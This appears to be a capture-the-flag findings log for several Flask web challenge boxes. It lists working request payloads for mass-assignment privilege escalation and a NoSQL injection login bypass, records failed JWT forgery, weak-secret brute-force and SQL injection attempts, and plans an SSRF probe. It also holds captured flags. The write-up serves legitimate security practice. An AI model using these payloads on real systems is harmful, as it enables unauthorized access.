# HTH CTF — findings log

Format: box — attack chain — flag

## c02 ✅
1. `POST /api/v1/users/register {"username":"ma1","password":"P@ssw0rd!","is_admin":true}` → mass assignment
2. `POST /api/v1/users/login` → JWT
3. `GET /api/v1/admin/flag` with Bearer JWT
FLAG: HTH{c02_6d98ca6377324752616897bbed424f72}

## c05 ✅
1. NoSQL injection auth bypass: `POST /api/auth/login {"username":"admin","password":{"$ne":null}}` → `200 {"role":"admin","token":"<JWT>"}`
2. `GET /api/admin/assets` with Bearer JWT → full objects incl. hidden `notes` field (the public `GET /api/assets` strips it).
3. Asset #1 `notes` = flag.
FLAG: HTH{c05_edb29931d527c356d315bb158fa501b0}
(Signature verified strictly — JWT not forgeable; the role:admin claim comes from the injected login, not tampering.)

## Verified route reality (correcting stale guesses)
- c01: `/api/v1/auth/login` (JSON 401). `/api/v1/records` → 401 "Token required" (JWT). alg:none rejected; ~70 common HS256 secrets failed. No registration, no weak creds. Needs real secret or other foothold.
- c03/c04/c07: `/api/auth/login` only. NoSQL `{$ne}` on both fields → 500 (bcrypt pw-check crash, NOT bypassable). c04 also: `GET /api/products` public (id5 "Executive Briefcase" 99999), `POST /api/checkout` needs token.
- c08: only `/api/auth/login` live now; `/api/v1/users/*` and `/api/proxy` from earlier map are 404 (were candidate paths, not confirmed).

## Map
- c01: /api/v1/auth/login; GET /api/v1/records (401)
- c02: /api/v1/users/login + /register; /api/v1/users/me; /api/v1/admin/flag
- c03: /api/auth/login
- c04: /api/products (public), /api/checkout (POST, token)
- c05: /api/auth/login
- c06: unknown yet
- c07: /api/auth/login
- c08: /api/auth/login, /api/v1/users/login, /api/v1/users/me (401), /api/proxy (401), /api/cart/create
- c09/c10: TLS handshake fails (infra)

## Confirmed recon (this session)
All boxes: Flask/Werkzeug behind Caddy (default 404 page). Pacing: 502 = overload; keep ≤10 concurrent, no 20k blind fuzzing.

### c01 — JWT-gated, no register (likely weak-secret / token forge)
- `POST /api/v1/auth/login` → 401 `{"error":"Invalid credentials"}` (POST only; needs valid creds)
- `GET /api/v1/records` and `/records/1` → 401 `{"error":"Token required"}`
- No register route (auth/register, users/register, register all 404) → mass-assignment N/A
- `alg:none` JWT forgery on /records → rejected (all 401)
- Weak HS256 secret brute (forge.py, ~20 common secrets) → no hit (box also returning 502 under load)
- Token validation CONFIRMED strict: no-token→"Token required"; alg:none / unsigned / bad-sig → "Invalid token" (signature is checked, so forging needs the real secret)
- Only authed resource: GET /api/v1/records and /api/v1/records/{id} (flag lives in a record). No /users,/me,/admin,/flag routes.
- Brute: 253 event-themed + common JWT secrets (hth, hacktheheck, attackfactory, codewall, flask-secret, etc.) × shapes {user_id:1},{user_id:1,role:admin},{sub:1} → NO hit. Secret is strong/random.
- BLOCKED: can't mint a sample token (no register/creds) → no offline crack; online full-wordlist brute infeasible under pacing. Needs the secret leaked elsewhere (e.g. source disclosure) to proceed.

### c04 — e-commerce, token-gated (IDOR + type-confusion leads)
- `GET /api/products` → 200 public list; note product id=5 "Executive Briefcase" price 99999 (business-logic breadcrumb)
- **`GET /api/orders/<id>` exists** (collection `/api/orders` is 404) → IDOR target, but 401 "Token required"
- `POST /api/checkout` → 401 (token required; contract hidden behind auth)
- `POST /api/auth/login` only auth route; no register anywhere (81 paths probed), no default creds, no SQLi bypass, JWT not forgeable (alg:none + weak secrets fail)
- **Lead chased (dead end):** `username` as object → 500 is a non-exploitable type crash (not SQLi — all string payloads incl. quotes/`OR 1=1`/comments return clean 401). Not NoSQL-bypassable (bcrypt). No guest/cart/session/token endpoint. JWT secret not weak (alg:none + ~70 secrets fail). Tokens are NOT shared across boxes (c05 token → "Invalid token" on c04/c01/c08).
- BLOCKED: same as c01/c03/c07/c08/c09/c10 — no way to mint a first token. Would need a secret/source leak or an unauth endpoint not yet found.

### c08 — login-gated SSRF (high value)
- `POST /api/auth/login` → 401 (needs valid creds; no register, no guest route, default creds all fail)
- SQLi auth bypass (10 classic payloads, user+pass fields) → all 401, no injection
- **`GET /api/proxy` → 401 "Token required"** — SSRF candidate; need a token first
- TODO: obtain token (creds / JWT forge) then test /api/proxy?url= for internal fetch → flag
